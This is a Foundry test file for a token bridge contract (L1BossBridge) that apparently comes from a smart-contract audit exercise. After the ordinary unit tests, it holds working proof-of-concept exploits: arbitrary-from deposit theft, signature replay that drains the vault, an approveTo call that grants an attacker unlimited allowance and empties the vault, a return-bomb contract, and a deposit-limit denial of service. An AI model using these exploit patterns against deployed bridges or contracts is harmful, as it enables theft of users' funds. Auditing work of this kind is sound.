// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import { Test, console2 } from "forge-std/Test.sol";
import { ECDSA } from "openzeppelin/contracts/utils/cryptography/ECDSA.sol";
import { MessageHashUtils } from "openzeppelin/contracts/utils/cryptography/MessageHashUtils.sol";
import { Ownable } from "openzeppelin/contracts/access/Ownable.sol";
import { Pausable } from "@openzeppelin/contracts/utils/Pausable.sol";
import { L1BossBridge, L1Vault } from "../src/L1BossBridge.sol";
import { IERC20 } from "openzeppelin/contracts/interfaces/IERC20.sol";
import { L1Token } from "../src/L1Token.sol";
import { ERC20 } from "openzeppelin/contracts/token/ERC20/ERC20.sol";

contract L1BossBridgeTest is Test {
    event Deposit(address from, address to, uint256 amount);

    address deployer = makeAddr("deployer");
    address user = makeAddr("user");
    address userInL2 = makeAddr("userInL2");
    Account operator = makeAccount("operator");

    L1Token token;
    L1BossBridge tokenBridge;
    L1Vault vault;

    function setUp() public {
        vm.startPrank(deployer);

        // Deploy token and transfer the user some initial balance
        token = new L1Token();
        token.transfer(address(user), 1000e18);

        // Deploy bridge
        tokenBridge = new L1BossBridge(IERC20(token));
        vault = tokenBridge.vault();

        // Add a new allowed signer to the bridge
        tokenBridge.setSigner(operator.addr, true);

        vm.stopPrank();
    }

    function testDeployerOwnsBridge() public {
        address owner = tokenBridge.owner();
        assertEq(owner, deployer);
    }

    function testBridgeOwnsVault() public {
        address owner = vault.owner();
        assertEq(owner, address(tokenBridge));
    }

    function testTokenIsSetInBridgeAndVault() public {
        assertEq(address(tokenBridge.token()), address(token));
        assertEq(address(vault.token()), address(token));
    }

    function testVaultInfiniteAllowanceToBridge() public {
        assertEq(token.allowance(address(vault), address(tokenBridge)), type(uint256).max);
    }

    function testOnlyOwnerCanPauseBridge() public {
        vm.prank(tokenBridge.owner());
        tokenBridge.pause();
        assertTrue(tokenBridge.paused());
    }

    function testNonOwnerCannotPauseBridge() public {
        vm.expectRevert(abi.encodeWithSelector(Ownable.OwnableUnauthorizedAccount.selector, address(this)));
        tokenBridge.pause();
    }

    function testOwnerCanUnpauseBridge() public {
        vm.startPrank(tokenBridge.owner());
        tokenBridge.pause();
        assertTrue(tokenBridge.paused());

        tokenBridge.unpause();
        assertFalse(tokenBridge.paused());
        vm.stopPrank();
    }

    function testNonOwnerCannotUnpauseBridge() public {
        vm.prank(tokenBridge.owner());
        tokenBridge.pause();
        assertTrue(tokenBridge.paused());

        vm.expectRevert(abi.encodeWithSelector(Ownable.OwnableUnauthorizedAccount.selector, address(this)));
        tokenBridge.unpause();
    }

    function testInitialSignerWasRegistered() public {
        assertTrue(tokenBridge.signers(operator.addr));
    }

    function testNonOwnerCannotAddSigner() public {
        vm.expectRevert(abi.encodeWithSelector(Ownable.OwnableUnauthorizedAccount.selector, address(this)));
        tokenBridge.setSigner(operator.addr, true);
    }

    function testUserCannotDepositWhenBridgePaused() public {
        vm.prank(tokenBridge.owner());
        tokenBridge.pause();

        vm.startPrank(user);
        uint256 amount = 10e18;
        token.approve(address(tokenBridge), amount);

        vm.expectRevert(Pausable.EnforcedPause.selector);
        tokenBridge.depositTokensToL2(user, userInL2, amount);
        vm.stopPrank();
    }

    function testUserCanDepositTokens() public {
        vm.startPrank(user);
        uint256 amount = 10e18;
        token.approve(address(tokenBridge), amount);

        vm.expectEmit(address(tokenBridge));
        emit Deposit(user, userInL2, amount);
        tokenBridge.depositTokensToL2(user, userInL2, amount);

        assertEq(token.balanceOf(address(tokenBridge)), 0);
        assertEq(token.balanceOf(address(vault)), amount);
        vm.stopPrank();
    }

    function testUserCannotDepositBeyondLimit() public {
        vm.startPrank(user);
        uint256 amount = tokenBridge.DEPOSIT_LIMIT() + 1;
        deal(address(token), user, amount);
        token.approve(address(tokenBridge), amount);

        vm.expectRevert(L1BossBridge.L1BossBridge__DepositLimitReached.selector);
        tokenBridge.depositTokensToL2(user, userInL2, amount);
        vm.stopPrank();
    }

    function testUserCanWithdrawTokensWithOperatorSignature() public {
        vm.startPrank(user);
        uint256 depositAmount = 10e18;
        uint256 userInitialBalance = token.balanceOf(address(user));

        token.approve(address(tokenBridge), depositAmount);
        tokenBridge.depositTokensToL2(user, userInL2, depositAmount);

        assertEq(token.balanceOf(address(vault)), depositAmount);
        assertEq(token.balanceOf(address(user)), userInitialBalance - depositAmount);

        (uint8 v, bytes32 r, bytes32 s) = _signMessage(_getTokenWithdrawalMessage(user, depositAmount), operator.key);
        tokenBridge.withdrawTokensToL1(user, depositAmount, v, r, s);

        assertEq(token.balanceOf(address(user)), userInitialBalance);
        assertEq(token.balanceOf(address(vault)), 0);
    }

    function testUserCannotWithdrawTokensWithUnknownOperatorSignature() public {
        vm.startPrank(user);
        uint256 depositAmount = 10e18;
        uint256 userInitialBalance = token.balanceOf(address(user));

        token.approve(address(tokenBridge), depositAmount);
        tokenBridge.depositTokensToL2(user, userInL2, depositAmount);

        assertEq(token.balanceOf(address(vault)), depositAmount);
        assertEq(token.balanceOf(address(user)), userInitialBalance - depositAmount);

        (uint8 v, bytes32 r, bytes32 s) =
            _signMessage(_getTokenWithdrawalMessage(user, depositAmount), makeAccount("unknownOperator").key);

        vm.expectRevert(L1BossBridge.L1BossBridge__Unauthorized.selector);
        tokenBridge.withdrawTokensToL1(user, depositAmount, v, r, s);
    }

    function testUserCannotWithdrawTokensWithInvalidSignature() public {
        vm.startPrank(user);
        uint256 depositAmount = 10e18;

        token.approve(address(tokenBridge), depositAmount);
        tokenBridge.depositTokensToL2(user, userInL2, depositAmount);
        uint8 v = 0;
        bytes32 r = 0;
        bytes32 s = 0;

        vm.expectRevert(ECDSA.ECDSAInvalidSignature.selector);
        tokenBridge.withdrawTokensToL1(user, depositAmount, v, r, s);
    }

    function testUserCannotWithdrawTokensWhenBridgePaused() public {
        vm.startPrank(user);
        uint256 depositAmount = 10e18;

        token.approve(address(tokenBridge), depositAmount);
        tokenBridge.depositTokensToL2(user, userInL2, depositAmount);

        (uint8 v, bytes32 r, bytes32 s) = _signMessage(_getTokenWithdrawalMessage(user, depositAmount), operator.key);
        vm.startPrank(tokenBridge.owner());
        tokenBridge.pause();

        vm.expectRevert(Pausable.EnforcedPause.selector);
        tokenBridge.withdrawTokensToL1(user, depositAmount, v, r, s);
    }

    function _getTokenWithdrawalMessage(address recipient, uint256 amount) private view returns (bytes memory) {
        return abi.encode(
            address(token), // target
            0, // value
            abi.encodeCall(IERC20.transferFrom, (address(vault), recipient, amount)) // data
        );
    }

    /**
     * Mocks part of the off-chain mechanism where there operator approves requests for withdrawals by signing them.
     * Although not coded here (for simplicity), you can safely assume that our operator refuses to sign any withdrawal
     * request from an account that never originated a transaction containing a successful deposit.
     */
    function _signMessage(
        bytes memory message,
        uint256 privateKey
    )
        private
        pure
        returns (uint8 v, bytes32 r, bytes32 s)
    {
        return vm.sign(privateKey, MessageHashUtils.toEthSignedMessageHash(keccak256(message)));
    }

    function testArbitraryFromAttack() public {
    address alice = makeAddr("alice");
    address attacker = makeAddr("attacker");
    vm.prank(deployer);
    token.transfer(address(alice), 1000e18);

    // Alice approves bridge
    vm.prank(alice);
    token.approve(address(tokenBridge), 500e18);

    uint256 aliceBalanceBefore = token.balanceOf(alice);

    // Attacker calls with Alice's address as 'from'
    vm.prank(attacker);
    tokenBridge.depositTokensToL2(alice, attacker, 100e18);

    // Alice lost tokens
    assertEq(token.balanceOf(alice), aliceBalanceBefore - 100e18);
    
    // Tokens in vault (will be minted to attacker on L2)
    assertEq(token.balanceOf(address(vault)), 100e18);
}

function testCanTransferFromVaultToVault() public {
    address attacker = makeAddr("attacker");
    
    uint256 vaultBalance = 500 ether;
    deal(address(token), address(vault), vaultBalance);
    
    // Trigger the deposit event, self transfer tokens to the vault
    vm.expectEmit(address(tokenBridge));
    emit Deposit(address(vault), attacker, vaultBalance);
    tokenBridge.depositTokensToL2(address(vault), attacker, vaultBalance);

    // Test being able to repeat the exploit
    vm.expectEmit(address(tokenBridge));
    emit Deposit(address(vault), attacker, vaultBalance);
    tokenBridge.depositTokensToL2(address(vault), attacker, vaultBalance);
}

function testSignatureReplay() public {
    uint256 vaultBalance = 500 ether;
    deal(address(token), address(vault), vaultBalance);

    // Setup: Deposit and get valid sig for withdraw
    vm.prank(user);
    token.approve(address(tokenBridge), 100e18);
    tokenBridge.depositTokensToL2(user, userInL2, 100e18);

    // After deposit: user -= 100e18, vault += 100e18 ( 500e18 + 100e18 = 600e18 )
    assertEq(token.balanceOf(user), 900e18);
    assertEq(token.balanceOf(address(vault)), 600e18);

    bytes memory message = _getTokenWithdrawalMessage(user, 100e18);
    (uint8 v, bytes32 r, bytes32 s) = _signMessage(message, operator.key);

    // First call: Legit
    tokenBridge.sendToL1(v, r, s, message);
    assertEq(token.balanceOf(user), 1000e18); // Received (900e18 + 100e18)

    // Replay: Same sig
    tokenBridge.sendToL1(v, r, s, message);
    assertEq(token.balanceOf(user), 1100e18); // Replayed! (1000e18 + 100e18)

    // Replay: Same sig
    tokenBridge.sendToL1(v, r, s, message);
    assertEq(token.balanceOf(user), 1200e18); // Replayed! (1000e18 + 100e18 + 100e18)

    // Vault drained extra
    assertEq(token.balanceOf(address(vault)), 300e18); // (600e18 - 300e18)
}

function testReplayWithDifferentCaller() public {
        console2.log("========== DIFFERENT CALLER REPLAY ==========");
        
        // Alice gets a valid signature
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        
        vm.startPrank(deployer);
        token.transfer(alice, 1000e18);
        vm.stopPrank();

        vm.startPrank(alice);
        token.approve(address(tokenBridge), 1000e18);
        tokenBridge.depositTokensToL2(alice, alice, 1000e18);
        vm.stopPrank();

        // Operator signs withdrawal for Alice
        bytes memory message = abi.encode(
            address(token),
            0,
            abi.encodeCall(IERC20.transferFrom, (address(vault), alice, 100e18))
        );

        bytes32 messageHash = MessageHashUtils.toEthSignedMessageHash(keccak256(message));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(operator.key, messageHash);

        // Alice withdraws (legitimate)
        vm.prank(alice);
        tokenBridge.sendToL1(v, r, s, message);
        console2.log("Alice withdrawn: 100 tokens");

        // 🚨 Bob can also use Alice's signature!
        // (because sendToL1 is public and doesn't check msg.sender)
        vm.prank(bob);
        tokenBridge.sendToL1(v, r, s, message);
        
        console2.log("Bob replayed Alice's signature!");
        console2.log("Alice lost another 100 tokens!");
        console2.log("Alice balance:", token.balanceOf(alice));
        console2.log("Bob balance:", token.balanceOf(bob));
    }

    function testArbitraryExternalCallExploit() public {
    address attacker = makeAddr("attacker");

    // Malicious message: Call token.approve(attacker, max) - arbitrary approve from bridge's perspective
    bytes memory maliciousData = abi.encodeCall(IERC20.approve, (attacker, type(uint256).max));
    bytes memory maliciousMessage = abi.encode(
        address(token), // target = token contract
        0,              // value = 0 (no ETH)
        maliciousData   // data = approve call
    );

    // Operator signs the malicious message
    (uint8 v, bytes32 r, bytes32 s) = _signMessage(maliciousMessage, operator.key);

    // Before: No allowance
    assertEq(token.allowance(address(tokenBridge), attacker), 0);

    // Attacker (or anyone) calls sendToL1 with malicious sig
    vm.prank(attacker);
    tokenBridge.sendToL1(v, r, s, maliciousMessage);

    // After: Arbitrary call executed - allowance set to max
    assertEq(token.allowance(address(tokenBridge), attacker), type(uint256).max);

    // Proof: Now attacker can transferFrom bridge's tokens (if any)
    // e.g., if bridge has tokens, attacker can drain
}

function testCrossChainReplay() public {
    // Simulate Chain 1 (Ethereum, chainId=1)
    bytes memory message = abi.encode(address(token), 0, abi.encodeCall(IERC20.transferFrom, (address(vault), user, 100e18)));
    bytes32 hash1 = MessageHashUtils.toEthSignedMessageHash(keccak256(abi.encodePacked(block.chainid, message))); // With chainId
    (uint8 v1, bytes32 r1, bytes32 s1) = vm.sign(operator.key, hash1);

    // Verify on Chain 1
    address signer1 = ECDSA.recover(hash1, v1, r1, s1);
    assertEq(signer1, operator.addr);

    // Simulate Chain 2 (ZKSync, assume different chainId)
    vm.chainId(324); // Cheat code to change chainId in test
    bytes32 hash2 = MessageHashUtils.toEthSignedMessageHash(keccak256(abi.encodePacked(block.chainid, message))); // Different hash

    // Replay sig from Chain 1 on Chain 2
    address signer2 = ECDSA.recover(hash2, v1, r1, s1);
    assertNotEq(signer2, operator.addr); // Fails to recover correct signer
}

function testSignatureNoExpiration() public {
    // Setup: Deposit to have funds in vault
    vm.prank(user);
    token.approve(address(tokenBridge), 100e18);
    tokenBridge.depositTokensToL2(user, userInL2, 100e18);

    uint256 initialUserBalance = token.balanceOf(user); // After deposit, e.g., 900e18
    uint256 initialVaultBalance = token.balanceOf(address(vault)); // 100e18

    // Generate signature at current time
    bytes memory message = _getTokenWithdrawalMessage(user, 100e18);
    (uint8 v, bytes32 r, bytes32 s) = _signMessage(message, operator.key);

    // Warp time forward by 1 year (31536000 seconds)
    vm.warp(block.timestamp + 365 days); // Or 31536000

    // Execute with old signature after time warp
    tokenBridge.sendToL1(v, r, s, message);

    // Assert: Withdrawal still succeeds (sig valid forever)
    assertEq(token.balanceOf(user), initialUserBalance + 100e18); // Funds received
    assertEq(token.balanceOf(address(vault)), initialVaultBalance - 100e18); // Vault drained

    // If expiration was implemented, this would revert
}

function testPublicAccessSignatureExecution() public {
    address attacker = makeAddr("attacker");

    // Setup: Deposit and generate sig for user
    vm.prank(user);
    token.approve(address(tokenBridge), 100e18);
    tokenBridge.depositTokensToL2(user, userInL2, 100e18);

    bytes memory message = _getTokenWithdrawalMessage(user, 100e18);
    (uint8 v, bytes32 r, bytes32 s) = _signMessage(message, operator.key);

    uint256 initialUserBalance = token.balanceOf(user);
    uint256 initialAttackerBalance = token.balanceOf(attacker);

    // Attacker executes user's signature (public function)
    vm.prank(attacker);
    tokenBridge.sendToL1(v, r, s, message);

    // Assert: Execution succeeds, but funds go to user (not attacker)
    assertEq(token.balanceOf(user), initialUserBalance + 100e18); // User receives
    assertEq(token.balanceOf(attacker), initialAttackerBalance); // Attacker gets nothing
    assertEq(token.balanceOf(address(vault)), 0); // Vault drained

    // Proves anyone can call, potentially front-running legitimate user
}

function testReturnBombGasConsumption() public {
    MaliciousTarget malicious = new MaliciousTarget();

    // Simulate signed message with malicious call
    bytes memory message = abi.encode(
        address(malicious),
        0,
        abi.encodeCall(MaliciousTarget.bomb, ())
    );
    (uint8 v, bytes32 r, bytes32 s) = _signMessage(message, operator.key);

    // Measure gas
    uint256 gasStart = gasleft();
    tokenBridge.sendToL1(v, r, s, message);
    uint256 gasUsed = gasStart - gasleft();

    // Assert: Gas used > normal (bomb effect)
    assertGt(gasUsed, 1_000_000); // Example threshold
}

function testIgnoredApproveFailure() public {
    MockToken mockToken = new MockToken();
    L1Vault mockVault = new L1Vault(IERC20(address(mockToken)));

    // Prank owner (bridge)
    vm.prank(address(tokenBridge)); // Assume bridge owns vault
    mockVault.approveTo(address(this), 100e18); // Call succeeds, but approve false

    // Check allowance: unchanged (0)
    assertEq(mockToken.allowance(address(mockVault), address(this)), 0);

    // Simulate withdrawal attempt: would fail in real
    vm.expectRevert("ERC20: insufficient allowance");
    mockToken.transferFrom(address(mockVault), address(this), 100e18);
}

function testOverWithdrawal() public {

    uint256 vaultBalance = 500 ether;
    deal(address(token), address(vault), vaultBalance); // vault has 500 tokens

    vm.prank(user);
    token.approve(address(tokenBridge), 100e18);
    tokenBridge.depositTokensToL2(user, userInL2, 100e18);
    assertEq(token.balanceOf(address(vault)), 600e18); // now 600 in vault

    // Sign over-amount
    bytes memory message = _getTokenWithdrawalMessage(user, 400e18);  // Withdraw 400 > 100
    (uint8 v, bytes32 r, bytes32 s) = _signMessage(message, operator.key);

    // Execute: Succeeds without check
    tokenBridge.sendToL1(v, r, s, message);

    // Assert: Withdrawn 400 > 100
    assertEq(token.balanceOf(address(vault)), 200e18); // Vault drained more than deposited
}

function testDepositLimitDoS() public {
    address attacker = makeAddr("attacker");
    uint256 dust = tokenBridge.DEPOSIT_LIMIT() / 100; // 1000 ether
    uint256 numDeposits = 99; // Fill 99%
    uint256 totalDust = dust * numDeposits; // 99,000 ether
    uint256 large = dust * 2; // 2000 ether > remaining 1000

    // Give attacker tokens
    deal(address(token), attacker, totalDust);

    vm.startPrank(attacker);
    token.approve(address(tokenBridge), totalDust);

    for (uint i = 0; i < numDeposits; i++) {
        tokenBridge.depositTokensToL2(attacker, attacker, dust);
    }
    vm.stopPrank();

    // Check vault near limit
    assertEq(token.balanceOf(address(vault)), totalDust);

    // Legitimate user
    vm.startPrank(user);
    token.approve(address(tokenBridge), large);
    vm.expectRevert(L1BossBridge.L1BossBridge__DepositLimitReached.selector);
    tokenBridge.depositTokensToL2(user, userInL2, large);
    vm.stopPrank();
}

function testApproveToExploit() public {
    address attacker = makeAddr("attacker");
    
    console2.log("========== H-4: approveTo Exploit ==========");
    
    // Setup: User deposits 100 tokens (available balance 1000e18 > 100e18)
    vm.startPrank(user);
    token.approve(address(tokenBridge), 100e18);
    tokenBridge.depositTokensToL2(user, userInL2, 100e18);
    vm.stopPrank();

    uint256 vaultBalance = token.balanceOf(address(vault));
    console2.log("\nInitial State:");
    console2.log("  Vault balance:", vaultBalance);
    console2.log("  Attacker balance:", token.balanceOf(attacker));

    // Attack: Craft malicious message
    console2.log("\nStep 1: Crafting malicious message...");
    bytes memory maliciousMessage = abi.encode(
        address(vault),
        0,
        abi.encodeCall(L1Vault.approveTo, (attacker, type(uint256).max))
    );
    console2.log("  Target: vault.approveTo(attacker, MAX)");

    // Operator signs malicious message
    console2.log("\nStep 2: Getting operator signature...");
    bytes32 messageHash = MessageHashUtils.toEthSignedMessageHash(
        keccak256(maliciousMessage)
    );
    (uint8 v, bytes32 r, bytes32 s) = vm.sign(operator.key, messageHash);
    console2.log("  Signature obtained");

    // Attacker executes
    console2.log("\nStep 3: Executing attack via sendToL1...");
    vm.prank(attacker);
    tokenBridge.sendToL1(v, r, s, maliciousMessage);
    console2.log("  sendToL1 executed successfully!");

    // Verify: Attacker has infinite allowance
    console2.log("\nStep 4: Verifying exploit...");
    uint256 allowance = token.allowance(address(vault), attacker);
    assertEq(allowance, type(uint256).max);
    console2.log("  Vault allowance to attacker:", allowance);
    console2.log("  SUCCESS: Attacker has MAX allowance!");

    // Attacker drains vault
    console2.log("\nStep 5: Draining vault...");
    vm.prank(attacker);
    token.transferFrom(address(vault), attacker, vaultBalance);
    console2.log("  Transferred all tokens from vault to attacker");

    // Final state
    console2.log("\nFinal State:");
    console2.log("  Vault balance:", token.balanceOf(address(vault)));
    console2.log("  Attacker balance:", token.balanceOf(attacker));
    
    assertEq(token.balanceOf(address(vault)), 0);
    assertEq(token.balanceOf(attacker), vaultBalance);
    
    console2.log("\n CRITICAL EXPLOIT CONFIRMED ");
    console2.log("Attacker stole:", vaultBalance / 1e18, "tokens");
}

}

contract MaliciousTarget {
    function bomb() external pure returns (bytes memory) {
        bytes memory largeData = new bytes(1_000_000); // 1MB bomb
        return largeData;
        
    }
}

// Mock ERC20 with failing approve
contract MockToken is ERC20 {
    constructor() ERC20("Mock", "MCK") {}
    function approve(address, uint256) public pure override returns (bool) {
        return false; // Simulate failure
    }
}